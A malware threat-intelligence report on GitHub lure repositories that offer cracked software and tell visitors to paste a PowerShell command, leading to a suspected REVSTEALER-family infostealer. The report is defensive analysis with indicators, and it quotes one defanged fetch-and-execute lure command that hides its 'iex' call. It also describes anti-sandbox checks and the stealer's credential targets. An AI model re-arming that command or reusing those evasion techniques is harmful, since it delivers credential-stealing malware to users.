# Cracked-Software Lures on Aged GitHub Accounts Lead to a Suspected Infostealer via PowerShell One-Liner

Category: infrastructure-setup-patterns  
Published: 2026-11-20  
Write-up: https://github.com/scoope3/groundwork/tree/main/cases/windows-defender-cc-lure-repos

Someone looking for a free copy of paid software finds a GitHub repository that seems to offer it, and the page asks them to paste one line into PowerShell. On the devtools8[.]lol chain, which we sent to the public Triage sandbox, that line fetched a loader script that used curl to download a password-protected archive and an unpacker and then started a program from the archive, and the whole chain took about ten seconds in the sandbox run. By a static read of its code, that program is taken to be an information stealer built to take browser logins and cookies, wallet data, password-manager data and the folders where developers keep keys and passwords.

## What the reader sees

The README names a commercial product and calls itself a "pre-activated, free setup", yet the lure in the first screenshot below holds none of that software. It has one file and one commit, and its topic tags are stuffed with search phrases. Further down the page it asks the reader to paste one line into PowerShell, and on a windows-defender[.]cc lure that line reads as below, defanged.

```
irm hxxps://windows-defender[.]cc/updater/Fix.ps1 | &(gcm i*x)
```

The wildcard in `gcm i*x` finds PowerShell's `iex` alias, so the word never appears in the README. The devtools8[.]lol lure finds the alias by another lookup and the power-shell[.]cc ones spell the command out in full, while the monolit[.]sbs ones split the host name in two so it never appears as one string.

Below the command, a troubleshooting section tells the reader to pause real-time antivirus protection and run the setup again. Of the 94 command READMEs we saved, the 23 for windows-defender[.]cc ask for an administrator terminal, and so does the git-software[.]cc repository shown below. A few lure repositories carry no command and point to the owner's GitHub Pages site. Repositories of this kind whose pages were followed are described in [github-lure-page-hops](../github-lure-page-hops/), and for any others we do not know where the page leads.

![A lure repository on GitHub with one README and a star count and topic tags full of search phrases and a PowerShell command to paste with the host name covered](images/c368307fd8c1.png)

*A lure repository on GitHub captured on November 20 with red boxes and labels added\. The host name in the two command lines is covered\.*

On 2026-11-30 the Groundwork sandbox browser tried one example lure repository for each of eight hosts, and the seven that loaded are shown below. For toolget2[.]lol GitHub showed its 404 page, and the table under Delivery hosts still counts that repository as up, because the status check confirmed it as not found only on 2026-12-01.

![Example lure repository page for windows\-defender\[\.\]cc](images/cdc54cac7f9e.png)

*Example lure repository for windows\-defender\[\.\]cc captured by the Groundwork sandbox browser on 2026\-11\-30\.*

![Example lure repository page for power\-shell\[\.\]cc](images/4bf5484e0af2.png)

*Example lure repository for power\-shell\[\.\]cc captured by the Groundwork sandbox browser on 2026\-11\-30\.*

![Top of an example lure repository page for ps\-ps\[\.\]cc](images/b9d000832362.png)

*Example lure repository for ps\-ps\[\.\]cc captured by the Groundwork sandbox browser on 2026\-11\-30\. Top of the page only\.*

![Top of an example lure repository page for monolit\[\.\]sbs](images/c700975cc34a.png)

*Example lure repository for monolit\[\.\]sbs captured by the Groundwork sandbox browser on 2026\-11\-30\. Top of the page only\.*

![Top of an example lure repository page for powershell\[\.\]lat](images/d0ffec7af7a7.png)

*Example lure repository for powershell\[\.\]lat captured by the Groundwork sandbox browser on 2026\-11\-30\. Top of the page only\.*

![Example lure repository page for devtools8\[\.\]lol](images/a964ec26e4a1.png)

*Example lure repository for devtools8\[\.\]lol captured by the Groundwork sandbox browser on 2026\-11\-30\.*

![Example lure repository page for git\-software\[\.\]cc](images/50aaf1422a01.png)

*Example lure repository for git\-software\[\.\]cc captured by the Groundwork sandbox browser on 2026\-11\-30\.*

## How the attack works

On the hosts we tested, the pasted command fetched a PowerShell loader script. We sent the devtools8[.]lol loader to the public Triage sandbox, which ran it on Windows 10 and Windows 11, and both runs show the same steps in the same order.

On Windows 10, PowerShell ran the loader, and curl then downloaded a password-protected archive and an unpacker from toolget2[.]lol. The unpacker opened the archive with its password into a folder under `%LOCALAPPDATA%`. The program from the archive started at about 6.3 seconds and exited at about 10.1 seconds, and from the start of the loader to the end of that program took about ten seconds. Two further steps are known only from reading the code and were not seen in the run.

Triage recorded no network traffic from the program and no child process, and none of its file-write or persistence signatures fired. The program's memory dumps point strongly to one of its anti-VM checks firing and sending it to a routine that sleeps a few seconds and exits, though that stays an inference.

The picture below shows that routine, the path the analysis reads as the one the program takes when a check for analysis machines makes it quit. The disassembler radare2 printed it from a memory dump that the public sandbox saved, and we fetched that dump again from the same run. Its SHA-256 starts and ends with the same characters as in the November analysis notes, which kept only those. In the code a random number is cut down to 0 to 7,999 and 2,000 is added, giving 2,000 to 9,999, read as milliseconds, so a pause of 2 to 10 seconds.

![radare2 disassembly that works out a pause of 2\,000 to 9\,999 and then makes two unnamed calls](images/0c089e4af47d.png)

*Saved output of a 2026\-12\-09 REMnux run\: radare2 disassembly at 0x1400274a8 in the memory dump from the public Triage run\. No names or notes added\.*

The two calls that follow have no names in a memory dump. The November static analysis read the first as a sleep for that pause and the second as the exit, with its code set to 0 just before it (`xor ecx, ecx`), the code for a program that finished normally. If that reading is right, the exit code gives no sign that a check made it quit.

The quickrun31[.]cc and pkgsetup[.]cc chains ran in Triage in the same order. Each fetched an archive and an unpacker from the host itself and then started a program from the archive, which started svchost.exe. The quickrun31[.]cc program was read statically and taken for a newer build of the same family, while the pkgsetup[.]cc program has not been read.

We never ran the monolit[.]sbs loader in a Windows sandbox, and in a Linux sandbox it stopped at its own check for Windows 10 or later. An earlier read of its body, not re-checked since, says it takes its archive from a file-sharing link and its unpacker from a GitHub release on another machine-made account. Its archive password reads as powershell[.]lat with one letter dropped and XX in place of the dot. That unpacker release had 48 downloads in its first 17 hours. Researchers fetch these files too, so a download is not a confirmed victim.

Three lures from 2026-11-17 also carry a macOS command for appget29[.]tools. In a public macOS sandbox the file it downloads profiled the machine and showed a fake "System Settings" password prompt.

For ps-ps[.]cc, power-shell[.]cc, git-software[.]cc and windows-defender[.]cc we never retrieved the scripts, and those hosts served nothing or no longer resolved on 2026-11-20. Other researchers report a different chain for git-software[.]cc (HiLleywyn/ward) and for an earlier host with the same script path (Zero-winter, 2026-09-04).

## What the code does

By a static read of its code, the program at the end of the devtools8[.]lol chain is taken to be an information stealer, and its task-list strings suggest it can download and run further tasks. Its code checks for virtual machines, analysis tools and ten interface languages. It decrypts its server address from a value built into the program, from a telegra[.]ph page and from a Polygon smart contract, and for this build that address is meta3[.]grovestack[.]one:443.

The program keeps 1,476 pieces of its text encrypted, and the analysis decrypted them from memory dumps. It is built to take browser logins and cookies, data of about 90 wallet products, password-manager data, and the folders and files `.ssh`, `.aws`, `.kube` and `.env`, where developers keep keys and passwords. Its task list has the fields `action`, `dl`, `dest`, `cmdline`, `hidden` and `elevate`.

Among the analysis tools it looks for are `x64dbg.exe`, `ida64.exe`, `ghidra.exe`, `fakenet.exe` and `joeboxcontrol.exe`, and it also checks for user or computer names such as `sandbox`, `malware`, `johndoe` and `cuckoo`. It stores those names only as hashes, a kind of fingerprint, and they were recovered by trying likely names until one matched.

The server address is hidden in three encrypted places, and one key opens all three to give the same address. The terminal run below repeats the two outside lookups for this build and for the second build described next, and it checks that the wallet made each contract. Because the page and the contract sit outside the program, a changed value there could point it to a new server without a new program, though both were unchanged on 2026-11-20.

![Terminal output for two builds\. Each shows the contract made by the wallet\, and a contract value and a telegra\.ph page that decrypt to the same server\.](images/b99d49130184.png)

*Terminal run on 2026\-12\-09\: each build\'s Polygon value and telegra\.ph page read live and decrypted with its key\. Values shortened\; no stealer server contacted\.*

The second build, listed as build 2026-11-19 in the terminal run and delivered from quickrun31[.]cc on 2026-11-20, has its own key, page and contract and decrypts its server address to log[.]travelvault[.]today:443. Those values were reported by a separate static-analysis session, whose reading is also the basis for calling the two builds one family, and we repeated the three decryptions here.

The table lists the main files behind the devtools8[.]lol, monolit[.]sbs, quickrun31[.]cc and macOS chains, each with its sha256.

| File | What it is | Size in bytes | sha256 |
|---|---|---|---|
| loader at devtools8[.]lol/j2sj9blzc | PowerShell loader script, same hash in three sandbox runs | 14,841 | fbaeb724f58c6c90c38e1af9333b265dabe6e6f78509b47a21da9f9db0db23ec |
| loader at monolit[.]sbs | PowerShell loader script, retrieved 2026-11-18 | 4,819 | 75cae8dc8680c83a30588f24bfb2902071396117b8fd48a982f8ab8d031ecc9d |
| 67q65idtq.rar | password-protected archive served by toolget2[.]lol | 3,286,078 | df3a3973900153a363e21385ca3394addac8d52c7547827dc334ebff75ee451b |
| bh3xm14ke1.exe | the stealer as delivered, packed and self-signed, hash reported by two analysis sessions | 3,460,200 | 9f293cda819b74342bb598291010ee02a96af71eb2dabc7ab4c94edea21afa9c |
| pt12owjk2s.exe | the second build as delivered from quickrun31[.]cc, packed | 2,622,928 | 9974033ff14688dba81c1e48a8cf0d4237815ea4c185c8a09fe584812457b576 |
| l1d2va.rar | its archive as served on 2026-11-20 | not recorded | 8a826a8d766d2fe7b0106e9435f319d8db02178a93a74cbdfa43c9094bf0c334 |
| macOS program from appget29[.]tools | universal Mach-O, fetched and run by Triage | 811,040 | eef29c3207e463e789555d227c0aae4013cd0d457f80c157b7eb59dcce89ba6f |

The unpacker the loader downloads is reported to be a genuine UnRAR build and is deliberately left out of the table. It is a stock build, so its hash is a weak indicator alone, though it is the same on all three hosts.

### Which family

Much of the reported behaviour overlaps Elastic Security Labs' description of REVSTEALER, with differences. Elastic's public YARA rules do not match this sample, so the family is an inference. The comparison below sets Elastic Security Labs' analysis of REVSTEALER, published on 2026-09-02, against the static pass, by which we mean the analysis sessions that read the sample's code without running it. In the quoted text, "my sample" is the first build, from the devtools8[.]lol chain.

The text below is quoted verbatim from the blog post.

> The oddest thing in my sample is a check of its own last 16 bytes for a fixed marker, which would bring up a window titled "Verification" with a random six-character code to type back. Because the file as delivered doesn't end in that marker, the static pass infers that no window appeared in the sandbox run. Elastic describes the same thing in REVSTEALER, as a watermark at the end of raw payloads, and says it discourages passing around unprotected copies and never triggers in packed builds. That would fit my packed sample if this is the same family, though for my sample the purpose is unconfirmed.
>
> I paired Elastic's description with the static pass's findings row by row myself, so any bad pairing is mine.
>
> | trait | Elastic on REVSTEALER | this sample, per the static pass |
> |---|---|---|
> | packing | VMProtect in most samples | a protector that looks like VMProtect |
> | regional kill switch | language and keyboard layout | both interface languages must match, and no keyboard-layout check was reported in the kill switch (a GetKeyboardLayout call is listed, under system inventory) |
> | sandbox scoring | ten weighted checks, quits at a score of 7 | seven scored checks with a threshold of 7, plus four hard checks |
> | name blacklists | compared by what Elastic calls a custom FNV-1a hash | FNV-style hash with a non-standard multiplier |
> | Polygon contract | holds an AES-encrypted fallback server address | holds an AES-encrypted server address |
> | telegra[.]ph dead drop | not mentioned | present |
> | Chrome app-bound encryption | bypass using a debugger and a hardware breakpoint | strings for the app-bound key, bypass method not established |
> | end-of-file marker | 16-byte marker triggers a prompt for a random six-character token | checks its own last 16 bytes and, on a fixed marker, shows a "Verification" window with a six-character code to type back |
>
> Going by how much of that table lines up, I think this is probably a newer REVSTEALER build, but I wouldn't call it confirmed. When the static pass ran Elastic's public YARA file (5 rules with 14 strings, four of the five written for REVSTEALER's add-on modules) against the unpacked image and the packed file, it got no match. Its own report says the miss neither confirms nor excludes the family.

A sibling build from the same download host was analysed first by Ethan Kawley (GitHub repository Ethan-Ka/toolget2-malware-analysis, 2026-11-03). Its contract comes from the wallet described under Infrastructure, and its server is listed in `indicators.csv` as a third-party report. Kawley calls the family of his build unconfirmed and treats REVSTEALER as a low-to-medium-confidence lead, noting that the contract in Elastic's report was created by a different wallet.

## Infrastructure

### Delivery hosts

Each command lure names a delivery host, and some also carry a macOS command for a second host, appget29[.]tools in three quickrun31[.]cc lures and pkgload2[.]tools in lures for pkgsetup[.]cc. The table shows the hosts as the Groundwork store held them on 2026-11-30. More than 400 lure repositories are listed in this case's indicator file, and more are added as they are found.

The earliest date comes from a repository's first commit where its history was pulled, and from GitHub's push time otherwise. For monolit[.]sbs it is the first lure content in repositories that name it now, since the five we read commit by commit named powershell[.]lat until 2026-11-11. The up column gives how many of a host's repositories the status check, which runs about once a day, had last found up, and the day that word last changed (a row is written only on a change). The loader column says whether the store holds a retrieved copy of the loader script. Some of the repositories the table counts are not in `indicators.csv`, and some had no status yet.

| Host | Repos | Earliest (first commit, else push) | Up (store word) | Loader script |
|---|---|---|---|---|
| ps-ps[.]cc | 206 | 2026-10-01 | 203 of 206 up, last change 2026-11-29 | no |
| monolit[.]sbs | 139 | 2026-10-30 | 76 of 136 up, last change 2026-11-30 | retrieved 2026-11-18 |
| quickrun31[.]cc | 35 | 2026-11-12 | 0 of 35 up, last change 2026-11-30 | no |
| power-shell[.]cc | 34 | 2026-10-18 | 34 of 34 up, last change 2026-11-25 | no |
| windows-defender[.]cc | 23 | 2026-11-08 | 7 of 23 up, last change 2026-11-29 | no |
| pkgload2[.]tools | 3 | - | no status recorded | retrieved 2026-11-26 |
| fastpkg64[.]cc | 3 | - | no status recorded | no |
| devtools8[.]lol | 1 | 2026-11-06 | 1 of 1 up, last change 2026-11-25 | retrieved 2026-11-18 |
| powershell[.]lat | 1 | 2026-11-01 | 1 of 1 up, last change 2026-11-25 | no |
| git-software[.]cc | 1 | 2026-11-04 | 1 of 1 up, last change 2026-11-25 | no |
| pkgsetup[.]cc | 1 | 2026-11-21 | 0 of 1 up, last change 2026-11-29 | retrieved 2026-11-26 |
| toolget2[.]lol | 1 | 2026-11-03 | 1 of 1 up, last change 2026-11-26 | no |
| appget29[.]tools | 0 | - | no status recorded | no |

appget29[.]tools appears only as the second, macOS command in three quickrun31[.]cc lures.

We retrieved the script at pkgload2[.]tools once, and it is written to download an archive from the same host. We did not retrieve that archive, so we do not know what it installs. A lure README created on 2026-11-26 names fastpkg64[.]cc in its paste command, and nothing was retrieved from that host.

One delivery host in the indicator list, bloodcheats[.]biz, is not in the table. When we added it on 2026-12-01, the READMEs of four repositories starred by known lure accounts linked to it outside a command. Its front page showed Download buttons when we loaded it that day. No archive or program file was requested while it loaded, and we retrieved none.

![urlscan\.io screenshot of a storefront for game cheats on bloodcheats\[\.\]biz](images/cbb2bfa9abc9.png)

*Screenshot\, 2026\-12\-17 \(UTC\)\. The page of bloodcheats\[\.\]biz as a public urlscan\.io scan of 2026\-11\-27 recorded it\. Cropped\.*

We read five monolit[.]sbs repositories commit by commit, and each README first named powershell[.]lat and was switched to monolit[.]sbs on 2026-11-11. On 2026-11-20, 52 of the 58 live monolit[.]sbs lures then known had their last commit on 2026-11-11, so the switch probably happened in those too.

### Registration and DNS

Registration dates and registrars below are from the Groundwork store as of 2026-11-30.

| Host | Registered | Registrar |
|---|---|---|
| ps-ps[.]cc | 2026-09-28 | NiceNIC |
| monolit[.]sbs | not recorded | not recorded |
| quickrun31[.]cc | 2026-11-10 | Dynadot |
| power-shell[.]cc | not recorded | not recorded |
| windows-defender[.]cc | 2026-11-04 | NiceNIC |
| pkgload2[.]tools | 2026-11-22 | Dynadot |
| fastpkg64[.]cc | 2026-11-25 | Dynadot |
| devtools8[.]lol | not recorded | not recorded |
| powershell[.]lat | not recorded | not recorded |
| git-software[.]cc | 2026-10-28 | NiceNIC |
| pkgsetup[.]cc | 2026-11-18 | Dynadot |
| toolget2[.]lol | not recorded | not recorded |
| appget29[.]tools | 2026-11-15 | Dynadot |

On 2026-11-20 the three hosts ps-ps[.]cc, git-software[.]cc and windows-defender[.]cc did not resolve. That same day power-shell[.]cc answered a connection with nothing, and powershell[.]lat had no such name in DNS.

git-software[.]cc and windows-defender[.]cc share nameservers, and devtools8[.]lol, toolget2[.]lol, quickrun31[.]cc and pkgsetup[.]cc all use one Cloudflare nameserver pair. The stealer's server names meta3[.]grovestack[.]one and log[.]travelvault[.]today use that pair too.

We repeated the lookups on 2026-12-11 with DNS and RDAP. RDAP now gives a registration day for the five hosts the store had none for, monolit[.]sbs on 2026-11-11, power-shell[.]cc on 2026-10-14, devtools8[.]lol on 2026-10-10, powershell[.]lat on 2026-10-26 and toolget2[.]lol on 2026-11-02, while the two .tools domains returned no RDAP record that day. Of the fourteen names, the thirteen hosts above and bloodcheats[.]biz, eight still answered with an address.

![terminal output of dns and registration lookups for the case hosts](images/eb95435b63f0.png)

*Screenshot\, 2026\-12\-11\. Live DNS answers and RDAP registration records for the hosts of this case looked up that day\. Hosts defanged\.*

### The wallet behind the server lookups

The first build's contract was created by a wallet that has created many contracts of nearly identical size since 2026-10-08, and that all of them are resolvers of this kind is an inference from their size and pattern. By 2026-11-20 three of the wallet's 188 contracts were tied to a malware build. By 2026-11-22 it had made 194, and the six newest could not be decrypted with any key we held. Four more builds whose contracts came from this wallet are described in [fake-desktop-app-share-links](../fake-desktop-app-share-links/).

### Other hosts in the indicator list

The host scheduler[.]echoform32[.]club is the server Ethan Kawley reported for the sibling build described under Which family, and we did not verify it ourselves.

The domain appkit69[.]lol and the addresses 192.162.199[.]246 and 192.162.199[.]249 have the role "host with the same page". Public urlscan.io scans recorded the same main document on them, byte for byte, as on appget29[.]tools, fastpkg64[.]cc, pkgload2[.]tools and quickrun31[.]cc. That match alone does not show that they delivered anything.

### The GitHub accounts

Most lure repositories sit on GitHub accounts that were created in batches in June, August and September 2026. Each of those accounts got one placeholder repository, with a name of eight random lowercase letters and a README holding eight random letters, and was then left alone. From 2026-10-01 at the latest those accounts began carrying the lure README, either in the placeholder itself or in a second repository beside it.

Every owner of a windows-defender[.]cc lure was created on 2026-06-11. The owners of 14 quickrun31[.]cc lures that we found later by following stars are newer and were created on 2026-11-01.

![The repositories tab of a lure repo owner with red boxes around the lure repo and an older empty repo with an eight letter random name](images/fbf6dd994c91.png)

*Repositories tab of the account owning the repo in the first screenshot captured on November 20\. It shows June 10 local time for a moment on June 11 UTC\.*

How the creation times cluster suggests that one party created the accounts in batches, though only three creation runs were checked account by account. On 2026-11-21 thousands of placeholder accounts of the same make were still untouched.

Accounts of the same make, one of them from a creation batch shared with this case's owners, were also seen carrying a different lure kit on other hosts. For that reason the host in the command is what shows whose lure a repository holds, whatever the shape or batch of the account.

Two sets of accounts were seen starring lures in bursts. On 2026-11-21 at least 296 accounts from one run of account numbers starred one monolit[.]sbs lure after another, and every one that still answered had been created that day. On 2026-11-22 a second set, most of it created nine days earlier, starred the first eleven of that day's new lures one at a time, in blocks of about 13 minutes.

### Fingerprints

| host | fingerprint | value | source |
| --- | --- | --- | --- |
| appget29[.]tools | address and country | 188[.]114[.]96[.]3 not available | urlscan 2026-11-25 |
| appget29[.]tools | AS number and name | AS13335 CLOUDFLARENET - Cloudflare, Inc., US | urlscan 2026-11-25 |
| appget29[.]tools | server header | cloudflare | urlscan 2026-11-25 |
| appget29[.]tools | page title | not available | urlscan 2026-11-25 |
| appget29[.]tools | HTTP status | 200 | urlscan 2026-11-25 |
| appget29[.]tools | PTR | not available | urlscan 2026-11-25 |
| appget29[.]tools | TLS issuer and valid from | YE1 2026-11-15 | urlscan 2026-11-25 |
| appget29[.]tools | certificate hash | not available from this source | urlscan 2026-11-25 |
| appget29[.]tools | SHA-256 of the main document | 109987ee4694cdb9187b7a3292f8bebfb2d0a5d9da65844a66fe5b736deaf7b0 | urlscan 2026-11-25 |
| appget29[.]tools | favicon SHA-256 and Shodan form | favicon hash: not verified | urlscan 2026-11-25 |
| appget29[.]tools | registration | not available: the registry did not answer | - |
| appget29[.]tools | JARM | not collected (needs a connection to the host) | - |
| bloodcheats[.]biz | address and country | 45[.]128[.]234[.]8 BG | urlscan 2026-11-27 |
| bloodcheats[.]biz | AS number and name | AS215428 shinomiya Mykyta Skorobohatko, UA | urlscan 2026-11-27 |
| bloodcheats[.]biz | server header | nginx/1.24.0 (Ubuntu) | urlscan 2026-11-27 |
| bloodcheats[.]biz | page title | Blood Software &#92;u2014 Game Tools &#38; Scripts | urlscan 2026-11-27 |
| bloodcheats[.]biz | HTTP status | 200 | urlscan 2026-11-27 |
| bloodcheats[.]biz | PTR | de-4442[.]hosted-by[.]shinomiya-hosting[.]com | urlscan 2026-11-27 |
| bloodcheats[.]biz | TLS issuer and valid from | YE1 2026-11-18 | urlscan 2026-11-27 |
| bloodcheats[.]biz | certificate hash | not available from this source | urlscan 2026-11-27 |
| bloodcheats[.]biz | SHA-256 of the main document | cbf20d1e9d5a3314f26996f2033184c7b48c73487c353f26eda5ff6bfefccbd1 | urlscan 2026-11-27 |
| bloodcheats[.]biz | favicon SHA-256 and Shodan form | none in the scan | urlscan 2026-11-27 |
| bloodcheats[.]biz | registration day and registrar | 2026-11-17 NameSilo, LLC | rdap 2026-12-17 |
| bloodcheats[.]biz | status words | client transfer prohibited, server transfer prohibited | rdap 2026-12-17 |
| bloodcheats[.]biz | name servers | carol[.]ns[.]cloudflare[.]com, oswald[.]ns[.]cloudflare[.]com | rdap 2026-12-17 |
| bloodcheats[.]biz | JARM | not collected (needs a connection to the host) | - |
| devtools8[.]lol | public scan | no public scan | urlscan |
| devtools8[.]lol | registration day and registrar | 2026-10-10 Dynadot Inc | rdap 2026-12-17 |
| devtools8[.]lol | status words | client transfer prohibited | rdap 2026-12-17 |
| devtools8[.]lol | name servers | adaline[.]ns[.]cloudflare[.]com, drake[.]ns[.]cloudflare[.]com | rdap 2026-12-17 |
| devtools8[.]lol | JARM | not collected (needs a connection to the host) | - |
| fastpkg64[.]cc | address and country | 2606&#58;4700&#58;3037&#58;&#58;6815&#58;59e0 not available | urlscan 2026-11-30 |
| fastpkg64[.]cc | AS number and name | AS13335 CLOUDFLARENET - Cloudflare, Inc., US | urlscan 2026-11-30 |
| fastpkg64[.]cc | server header | cloudflare | urlscan 2026-11-30 |
| fastpkg64[.]cc | page title | not available | urlscan 2026-11-30 |
| fastpkg64[.]cc | HTTP status | 200 | urlscan 2026-11-30 |
| fastpkg64[.]cc | PTR | not available | urlscan 2026-11-30 |
| fastpkg64[.]cc | TLS issuer and valid from | YE2 2026-11-25 | urlscan 2026-11-30 |
| fastpkg64[.]cc | certificate hash | not available from this source | urlscan 2026-11-30 |
| fastpkg64[.]cc | SHA-256 of the main document | 109987ee4694cdb9187b7a3292f8bebfb2d0a5d9da65844a66fe5b736deaf7b0 | urlscan 2026-11-30 |
| fastpkg64[.]cc | favicon SHA-256 and Shodan form | favicon hash: not verified | urlscan 2026-11-30 |
| fastpkg64[.]cc | registration day and registrar | 2026-11-25 Dynadot Inc | rdap 2026-12-17 |
| fastpkg64[.]cc | status words | client transfer prohibited | rdap 2026-12-17 |
| fastpkg64[.]cc | name servers | adaline[.]ns[.]cloudflare[.]com, drake[.]ns[.]cloudflare[.]com | rdap 2026-12-17 |
| fastpkg64[.]cc | JARM | not collected (needs a connection to the host) | - |
| git-software[.]cc | address and country | 109[.]238[.]86[.]133 GB | urlscan 2026-11-05 |
| git-software[.]cc | AS number and name | AS201738 UFO-TECHNOLOGIES-LIMITED UFO TECHNOLOGIES LIMITED, GB | urlscan 2026-11-05 |
| git-software[.]cc | server header | Apache | urlscan 2026-11-05 |
| git-software[.]cc | page title | 403 Forbidden | urlscan 2026-11-05 |
| git-software[.]cc | HTTP status | 403 | urlscan 2026-11-05 |
| git-software[.]cc | PTR | not available | urlscan 2026-11-05 |
| git-software[.]cc | TLS issuer and valid from | YR1 2026-10-31 | urlscan 2026-11-05 |
| git-software[.]cc | certificate hash | not available from this source | urlscan 2026-11-05 |
| git-software[.]cc | SHA-256 of the main document | ae64a531932b0973e0d127a108498ccc9bf9518a88fb4556b5c8f376f0a33ca5 | urlscan 2026-11-05 |
| git-software[.]cc | favicon SHA-256 and Shodan form | favicon hash: not verified | urlscan 2026-11-05 |
| git-software[.]cc | registration day and registrar | 2026-10-28 NICENIC INTERNATIONAL GROUP CO., LIMITED | rdap 2026-12-17 |
| git-software[.]cc | status words | client delete prohibited, client transfer prohibited | rdap 2026-12-17 |
| git-software[.]cc | name servers | coral[.]spicas[.]top, harbor[.]spicas[.]top | rdap 2026-12-17 |
| git-software[.]cc | JARM | not collected (needs a connection to the host) | - |
| log[.]travelvault[.]today | public scan | no public scan | urlscan |
| log[.]travelvault[.]today | registration | registration: not shown | - |
| log[.]travelvault[.]today | JARM | not collected (needs a connection to the host) | - |
| meta3[.]grovestack[.]one | public scan | no public scan | urlscan |
| meta3[.]grovestack[.]one | registration | registration: not shown | - |
| meta3[.]grovestack[.]one | JARM | not collected (needs a connection to the host) | - |
| monolit[.]sbs | address and country | 104[.]21[.]38[.]84 not available | urlscan 2026-11-18 |
| monolit[.]sbs | AS number and name | AS13335 CLOUDFLARENET - Cloudflare, Inc., US | urlscan 2026-11-18 |
| monolit[.]sbs | server header | cloudflare | urlscan 2026-11-18 |
| monolit[.]sbs | page title | 403 Forbidden | urlscan 2026-11-18 |
| monolit[.]sbs | HTTP status | 403 | urlscan 2026-11-18 |
| monolit[.]sbs | PTR | not available | urlscan 2026-11-18 |
| monolit[.]sbs | TLS issuer and valid from | YE2 2026-11-11 | urlscan 2026-11-18 |
| monolit[.]sbs | certificate hash | not available from this source | urlscan 2026-11-18 |
| monolit[.]sbs | SHA-256 of the main document | 1fd41044ee01cd8494997d8c24d06e6d9974798cc850f13a91cddefa44114047 | urlscan 2026-11-18 |
| monolit[.]sbs | favicon SHA-256 and Shodan form | favicon hash: not verified | urlscan 2026-11-18 |
| monolit[.]sbs | registration day and registrar | 2026-11-11 Hosting Concepts B[.]V. d/b/a Registrar[.]eu | rdap 2026-12-17 |
| monolit[.]sbs | status words | server transfer prohibited, client transfer prohibited | rdap 2026-12-17 |
| monolit[.]sbs | name servers | henry[.]ns[.]cloudflare[.]com, olivia[.]ns[.]cloudflare[.]com | rdap 2026-12-17 |
| monolit[.]sbs | JARM | not collected (needs a connection to the host) | - |
| pkgload2[.]tools | address and country | 104[.]21[.]28[.]64 not available | urlscan 2026-11-29 |
| pkgload2[.]tools | AS number and name | AS13335 CLOUDFLARENET - Cloudflare, Inc., US | urlscan 2026-11-29 |
| pkgload2[.]tools | server header | cloudflare | urlscan 2026-11-29 |
| pkgload2[.]tools | page title | not available | urlscan 2026-11-29 |
| pkgload2[.]tools | HTTP status | 200 | urlscan 2026-11-29 |
| pkgload2[.]tools | PTR | not available | urlscan 2026-11-29 |
| pkgload2[.]tools | TLS issuer and valid from | YE1 2026-11-22 | urlscan 2026-11-29 |
| pkgload2[.]tools | certificate hash | not available from this source | urlscan 2026-11-29 |
| pkgload2[.]tools | SHA-256 of the main document | 109987ee4694cdb9187b7a3292f8bebfb2d0a5d9da65844a66fe5b736deaf7b0 | urlscan 2026-11-29 |
| pkgload2[.]tools | favicon SHA-256 and Shodan form | favicon hash: not verified | urlscan 2026-11-29 |
| pkgload2[.]tools | registration | not available: the registry did not answer | - |
| pkgload2[.]tools | JARM | not collected (needs a connection to the host) | - |
| pkgsetup[.]cc | address and country | 104[.]21[.]77[.]104 not available | urlscan 2026-11-25 |
| pkgsetup[.]cc | AS number and name | AS13335 CLOUDFLARENET - Cloudflare, Inc., US | urlscan 2026-11-25 |
| pkgsetup[.]cc | server header | cloudflare | urlscan 2026-11-25 |
| pkgsetup[.]cc | page title | not available | urlscan 2026-11-25 |
| pkgsetup[.]cc | HTTP status | 200 | urlscan 2026-11-25 |
| pkgsetup[.]cc | PTR | not available | urlscan 2026-11-25 |
| pkgsetup[.]cc | TLS issuer and valid from | YE1 2026-11-18 | urlscan 2026-11-25 |
| pkgsetup[.]cc | certificate hash | not available from this source | urlscan 2026-11-25 |
| pkgsetup[.]cc | SHA-256 of the main document | efe95331de71c74f2f415973bba2dbe11e13b82758de9ae49b89e69da6ede61a | urlscan 2026-11-25 |
| pkgsetup[.]cc | favicon SHA-256 and Shodan form | favicon hash: not verified | urlscan 2026-11-25 |
| pkgsetup[.]cc | registration day and registrar | 2026-11-18 Dynadot Inc | rdap 2026-12-17 |
| pkgsetup[.]cc | status words | client hold, client transfer prohibited | rdap 2026-12-17 |
| pkgsetup[.]cc | name servers | not available | rdap 2026-12-17 |
| pkgsetup[.]cc | JARM | not collected (needs a connection to the host) | - |
| power-shell[.]cc | address and country | not available not available | urlscan 2026-11-19 |
| power-shell[.]cc | AS number and name | not available not available | urlscan 2026-11-19 |
| power-shell[.]cc | server header | not available | urlscan 2026-11-19 |
| power-shell[.]cc | page title | not available | urlscan 2026-11-19 |
| power-shell[.]cc | HTTP status | not available | urlscan 2026-11-19 |
| power-shell[.]cc | PTR | not available | urlscan 2026-11-19 |
| power-shell[.]cc | TLS issuer and valid from | not available not available | urlscan 2026-11-19 |
| power-shell[.]cc | certificate hash | not available from this source | urlscan 2026-11-19 |
| power-shell[.]cc | SHA-256 of the main document | not available | urlscan 2026-11-19 |
| power-shell[.]cc | favicon SHA-256 and Shodan form | none in the scan | urlscan 2026-11-19 |
| power-shell[.]cc | registration day and registrar | 2026-10-14 NICENIC INTERNATIONAL GROUP CO., LIMITED | rdap 2026-12-17 |
| power-shell[.]cc | status words | client delete prohibited, client transfer prohibited | rdap 2026-12-17 |
| power-shell[.]cc | name servers | ns1[.]afraid[.]org, ns2[.]afraid[.]org, ns3[.]afraid[.]org, ns4[.]afraid[.]org | rdap 2026-12-17 |
| power-shell[.]cc | JARM | not collected (needs a connection to the host) | - |
| powershell[.]lat | address and country | 172[.]67[.]190[.]48 not available | urlscan 2026-11-10 |
| powershell[.]lat | AS number and name | AS13335 CLOUDFLARENET - Cloudflare, Inc., US | urlscan 2026-11-10 |
| powershell[.]lat | server header | cloudflare | urlscan 2026-11-10 |
| powershell[.]lat | page title | 403 Forbidden | urlscan 2026-11-10 |
| powershell[.]lat | HTTP status | 403 | urlscan 2026-11-10 |
| powershell[.]lat | PTR | not available | urlscan 2026-11-10 |
| powershell[.]lat | TLS issuer and valid from | YE2 2026-10-26 | urlscan 2026-11-10 |
| powershell[.]lat | certificate hash | not available from this source | urlscan 2026-11-10 |
| powershell[.]lat | SHA-256 of the main document | 0176cbfa79eece351bd1ca4e1fd43225c591a83eb677747051da90e42d9cd613 | urlscan 2026-11-10 |
| powershell[.]lat | favicon SHA-256 and Shodan form | favicon hash: not verified | urlscan 2026-11-10 |
| powershell[.]lat | registration day and registrar | 2026-10-26 NameSilo, LLC | rdap 2026-12-17 |
